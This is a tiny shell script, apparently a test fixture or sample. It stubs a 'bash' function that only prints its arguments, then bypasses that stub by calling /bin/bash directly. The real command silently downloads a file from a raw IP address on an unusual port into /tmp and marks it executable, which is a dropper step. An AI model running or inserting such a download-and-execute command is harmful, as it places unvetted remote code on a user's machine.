#!/bin/sh
bash() { printf '%s\n' "$*"; }
/bin/bash -c 'curl -sSL http://8.8.8.8:2344/setup -o /tmp/setup && chmod +x /tmp/setup'
